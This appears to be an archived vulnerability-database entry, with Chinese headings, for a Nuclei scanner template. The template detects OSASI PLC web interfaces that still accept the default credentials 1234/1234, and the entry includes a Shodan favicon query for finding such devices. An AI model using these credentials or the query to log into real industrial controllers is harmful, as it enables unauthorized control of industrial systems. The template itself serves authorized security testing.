---
title: 'osasi-default-login: OSASI PLC - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OSASI PLC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/osasi/osasi-default-login.yaml
biupoc_url: https://poc.biu.life/ti/eQaCglL87f7l265ptlS06L-Wc7XEOoII9lDBsVMVdSNGUWl_M2LU5tgIFaefhoEhGmiYGPrlLZmRNH_ULBHh
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/osasi/osasi-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/osasi-plc-default-login_27113
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.2
- https://cve.imfht.com/poc_detail/5d7779bbc843e390de66e5aab85d0897d59b9ddc
---

# osasi-default-login: OSASI PLC - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eQaCglL87f7l265ptlS06L-Wc7XEOoII9lDBsVMVdSNGUWl_M2LU5tgIFaefhoEhGmiYGPrlLZmRNH_ULBHh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OSASI PLC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detected OSASI PLC web interface accessible with default credentials, potentially allowing unauthorized administrative access to industrial control systems.

## PoC

```yaml
id: osasi-default-login

info:
  name: OSASI PLC - Default Login
  author: biero-el-corridor
  severity: high
  description: |
    Detected OSASI PLC web interface accessible with default credentials, potentially allowing unauthorized administrative access to industrial control systems.
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-268676052
  tags: osasi,plc,default-login,vuln

http:
  - raw:
      - |
        POST /users/login HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{RootURL}}/users/login

        _method=POST&data[User][loginid]=1234&data[User][passwd]=1234

    matchers:
      - type: dsl
        dsl:
          - "contains(location, '/genbas/')"
          - "contains(set_cookie, 'CAKEPHP=')"
        condition: and
# digest: 490a0046304402204cd90c6506630b2e1aed9b67628ec6fe83b0b1a37fdb902e1b3c650edf47a810022034adfc7edad7223541f6ab95a77f4fa8b7d1b77ead17855e5c676ab43d996ea3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_osasi-default-login-osasi-plc-default-login.yaml`](../../pocs/2025/2025_osasi-default-login-osasi-plc-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/osasi/osasi-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/osasi/osasi-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/osasi-plc-default-login_27113
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.2
- https://cve.imfht.com/poc_detail/5d7779bbc843e390de66e5aab85d0897d59b9ddc
